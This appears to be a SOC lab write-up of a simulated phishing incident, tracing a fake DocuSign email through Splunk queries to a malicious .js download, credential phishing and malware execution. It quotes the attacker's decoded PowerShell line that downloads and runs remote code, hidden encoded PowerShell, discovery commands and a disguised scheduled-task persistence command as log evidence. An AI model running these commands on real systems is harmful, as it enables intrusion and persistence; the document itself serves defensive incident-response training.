Ticket 1044 - Fake DocuSign invoice leads to malware (in progress)
Lab: simulated company NovaTech, logs from email gateway, proxy, Windows Security, DNS, firewall and Linux, all loaded in Splunk (index novatech-logs). I worked it like an L1 ticket, one question at a time.

The ticket: Maria from Finance called the helpdesk on 16 Dec. She opened a DocuSign invoice that morning and since then her laptop is slow.

Step 1 - Find the email
index="novatech-logs" recipient="maria.ionescu@novatech.ro" sender_domain="docusign-secure-review.com"
| table sender subject src_ip
Sender sign@docusign-secure-review[.]com, subject "Please review and sign: Invoice_7731", sent from 45.155.205.233. On AbuseIPDB this IP is a Russian cloud host (cloud.ru) with a 0% score but 1601 old reports for brute force and port scanning. The score dropped only because nobody reported it in the last 4 months, so I didn't treat it as clean.

Step 2 - Who else got it
index="novatech-logs" sender_domain="docusign-secure-review.com"
| stats count by recipient action
6 employees received it and it was Delivered to all of them. So this is not just Maria's problem.

Step 3 - Who clicked
index="novatech-logs" log_type="proxy:web" url_domain="docusign-secure-review.com"
| table _time user action method url_path
Three people visited the site and each did something different:

Elena only opened the page. Lowest risk.
Andrei opened the page and then sent a POST to /login.php. He typed his company credentials into the fake page, so his account has to be treated as compromised.
Maria downloaded /download/Invoice_7731.js. A .js file is a script, not an invoice.
Step 4 - Did the script run on Maria's laptop
The proxy only proves the download. To prove it ran I looked at Windows Event ID 4688 (a new process was created).

index="novatech-logs" user="maria.ionescu" event_id="4688"
| table _time user process_name parent_process command_line
Most lines were normal (Outlook, Excel, Notepad, svchost started by services.exe). The bad chain, in order:

explorer.exe started wscript.exe with Invoice_7731.js. Maria double-clicked the file.
wscript.exe started powershell.exe -nop -w hidden -enc ... The window was hidden, so Maria saw nothing. I decoded the Base64 in CyberChef (From Base64 + Remove null bytes) and got: IEX (New-Object Net.WebClient).DownloadString('hxxps://update-cdn-check[.]net/a'). It downloads code from the attacker's server and runs it right away.
whoami /all, to see what rights the account has (discovery).
net group "Domain Admins" /domain, to get the list of admin accounts, which are the next targets.
schtasks /create /tn "OneDriveUpdate" /tr "...\AppData\Roaming\odupd.exe" /sc onlogon. A scheduled task that starts the malware every time Maria logs in, so it survives a restart (persistence). The OneDrive name is there so it looks harmless (masquerading).

What I would do so far:
Isolate Maria's laptop from the network.
Reset Andrei's password, end his active sessions and check what his account did after 11:50.
Delete the email from all 6 inboxes.
Block docusign-secure-review[.]com, update-cdn-check[.]net and 45.155.205.233.
IOCs so far
45.155.205.233 (sending IP)
docusign-secure-review[.]com (phishing site)
update-cdn-check[.]net (payload server)
Invoice_7731.js, odupd.exe
Scheduled task "OneDriveUpdate"
Next
Network logs: who Maria's laptop talks to after the infection, and whether the attacker used the admin list.
